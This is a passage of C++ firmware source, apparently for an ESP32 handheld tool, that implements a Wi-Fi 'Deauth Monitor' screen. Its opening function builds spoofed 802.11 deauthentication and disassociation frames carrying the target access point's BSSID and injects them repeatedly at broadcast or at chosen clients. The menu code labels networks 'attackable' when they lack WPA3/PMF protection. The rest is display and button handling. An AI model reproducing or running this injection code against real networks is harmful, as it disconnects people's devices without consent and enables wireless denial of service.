      uint8_t pkt[26] = {0xc0,0x00,0x3a,0x01, 0xff,0xff,0xff,0xff,0xff,0xff,
                         0,0,0,0,0,0, 0,0,0,0,0,0, 0xf0,0xff,0x02,0x00};
      memcpy(&pkt[10], _target.bssid, 6);
      memcpy(&pkt[16], _target.bssid, 6);
      memcpy(&pkt[22], &_seq, 2); _seq++;
      esp_wifi_set_channel(_target.channel, WIFI_SECOND_CHAN_NONE);
      esp_wifi_80211_tx(WIFI_IF_AP, pkt, sizeof(pkt), false);
      pkt[0] = 0xa0;
      esp_wifi_80211_tx(WIFI_IF_AP, pkt, sizeof(pkt), false);
    } else {
      for (uint8_t i = 0; i < _selectedClientCount; ++i) {
        uint8_t pkt[26] = {0xc0,0x00,0x3a,0x01, 0,0,0,0,0,0,
                           0,0,0,0,0,0, 0,0,0,0,0,0, 0xf0,0xff,0x02,0x00};
        memcpy(&pkt[4], _selectedClients[i], 6);
        memcpy(&pkt[10], _target.bssid, 6);
        memcpy(&pkt[16], _target.bssid, 6);
        memcpy(&pkt[22], &_seq, 2); _seq++;
        esp_wifi_set_channel(_target.channel, WIFI_SECOND_CHAN_NONE);
        esp_wifi_80211_tx(WIFI_IF_AP, pkt, sizeof(pkt), false);
        pkt[0] = 0xa0;
        esp_wifi_80211_tx(WIFI_IF_AP, pkt, sizeof(pkt), false);
      }
    }
    delay(1);
  }
}

void DeauthMonitorScreen::onUpdate() {
  if (_state != STATE_DEAUTHING) return;
  uint32_t now = millis();
  if (now - _lastInject >= 100) {
    _lastInject = now;
    _injectDeauth();
    _monitor.addSent(_selectedClientCount ? _selectedClientCount : 1);
    _monitor.poll();
    onRender();
  }
}

void DeauthMonitorScreen::onRender() {
  if (_state == STATE_DEAUTHING) {
    _monitor.draw(0, 20, tft.width(), tft.height() - 20);
    return;
  }
  if (_state == STATE_MAIN)
    _drawMenu(0, 20, tft.width(), tft.height() - 20,
              _mainItems, _mainCount, _mainSel, _mainScroll, "[Press] Select");
  else if (_state == STATE_SELECT_WIFI)
    _drawMenu(0, 20, tft.width(), tft.height() - 20,
              _scanItems, _scanCount + 1, _scanSel, _scanScroll, "[Press] Select");
  else if (_state == STATE_SELECT_CLIENTS)
    _drawMenu(0, 20, tft.width(), tft.height() - 20,
              _clientItems, _clientCount, _clientSel, _clientScroll, "[Press] Toggle");
}

void DeauthMonitorScreen::onBack() {
  if (_state == STATE_SELECT_WIFI || _state == STATE_SELECT_CLIENTS) _showMain();
  else if (_state == STATE_DEAUTHING) _stopDeauth();
}

void DeauthMonitorScreen::handleInput(int8_t dir) {
  if (_state == STATE_DEAUTHING) {
    if (dir == 5) { if (!_monitor.onBack()) _stopDeauth(); onRender(); return; }
    if (dir == 4) { _monitor.onPress(); onRender(); return; }
    if (dir == 1 || dir == 3) { _monitor.onScroll(+1); onRender(); return; }
    if (dir == 0 || dir == 2) { _monitor.onScroll(-1); onRender(); return; }
    return;
  }
  int* selPtr = (_state == STATE_MAIN) ? &_mainSel :
                (_state == STATE_SELECT_WIFI) ? &_scanSel : &_clientSel;
  int count = (_state == STATE_MAIN) ? _mainCount :
              (_state == STATE_SELECT_WIFI) ? _scanCount + 1 : _clientCount;
  if (count <= 0) return;
  if (dir == 0) { *selPtr = (*selPtr == 0) ? count - 1 : *selPtr - 1; onRender(); }
  else if (dir == 1) { *selPtr = (*selPtr >= count - 1) ? 0 : *selPtr + 1; onRender(); }
  else if (dir == 4) { onItemSelected(*selPtr); }
  else if (dir == 5) { onBack(); }
}

void DeauthMonitorScreen::_drawMenu(int x, int y, int w, int h,
                                    MenuItem* items, int count,
                                    int selected, int& scrollOffset, const char* hint) {
  const int hdrH = 16, itemH = 22, footerH = 14;
  const int bodyH = h - hdrH - footerH;
  const int visible = bodyH / itemH;
  if (selected < scrollOffset) scrollOffset = selected;
  if (selected >= scrollOffset + visible) scrollOffset = selected - visible + 1;
  if (scrollOffset < 0) scrollOffset = 0;

  tft.fillRect(x, y, w, h, SOC_BG);
  tft.drawRect(x, y, w, h, SOC_BORDER);
  tft.fillRect(x + 1, y + 1, w - 2, hdrH, SOC_PANEL);
  tft.setTextSize(1);
  tft.setTextDatum(TL_DATUM);
  tft.setTextColor(SOC_CYAN, SOC_PANEL);
  tft.drawString("DEAUTH MONITOR // SETUP", x + 4, y + 4);

  const int listTop = y + hdrH + 2;
  for (int i = 0; i < visible && i + scrollOffset < count; ++i) {
    int idx = i + scrollOffset;
    int rowY = listTop + i * itemH;
    bool sel = (idx == selected);
    uint16_t bg = sel ? bruceConfig.priColor : SOC_PANEL;

    tft.fillRoundRect(x + 3, rowY + 2, w - 6, itemH - 4, 3, bg);

    // UniGeek-style color:
    // If attackable -> RSSI color (green/yellow/red based on signal);
    // If NOT attackable (WPA3/PMF/bad ch) -> force RED.
    uint16_t fg = SOC_CYAN;
    if (items[idx].hasRssi) {
      fg = items[idx].attackable ? _rssiColor(items[idx].rssi) : SOC_RED;
    }

    tft.setTextDatum(TL_DATUM);
    tft.setTextColor(sel ? SOC_WHITE : fg, bg);
    tft.drawString(items[idx].label ? items[idx].label : "", x + 8, rowY + 6);
    if (items[idx].value.length() > 0) {
      tft.setTextDatum(TR_DATUM);
      tft.setTextColor(sel ? TFT_WHITE : SOC_CYAN_DIM, bg);
      tft.drawString(items[idx].value.c_str(), x + w - 8, rowY + 6);
    }
  }
  if (count > visible) {
    int sbX = x + w - 3, trackH = visible * itemH;
    int sbH = max(8, trackH * visible / count);
    int sbY = (trackH - sbH) * scrollOffset / max(1, count - visible);
    tft.fillRect(sbX, listTop + sbY, 2, sbH, SOC_CYAN);
  }
  int footerTop = y + h - footerH;
  tft.fillRect(x + 1, footerTop, w - 2, footerH - 1, SOC_PANEL);
  tft.setTextDatum(BC_DATUM);
  tft.setTextColor(SOC_MUTED, SOC_PANEL);
  tft.drawString(hint, x + w / 2, y + h - 2);
  tft.setTextDatum(TL_DATUM);
}

void run_deauth_monitor() {
  static DeauthMonitorScreen* screen = nullptr;
  if (screen) return;
  screen = new DeauthMonitorScreen();
  screen->onInit();

  uint32_t lastNav = 0;

  while (true) {
    const uint32_t now = millis();
    if (now - lastNav > 180) {
      if (check(PrevPress)) { lastNav = now; screen->handleInput(0); }
      else if (check(NextPress)) { lastNav = now; screen->handleInput(1); }
    }
    if (check(SelPress)) { screen->handleInput(4); delay(50); }
    if (check(EscPress)) { screen->handleInput(5); delay(50); break; }

    screen->onUpdate();
    delay(10);
  }

  delete screen;
  screen = nullptr;
}
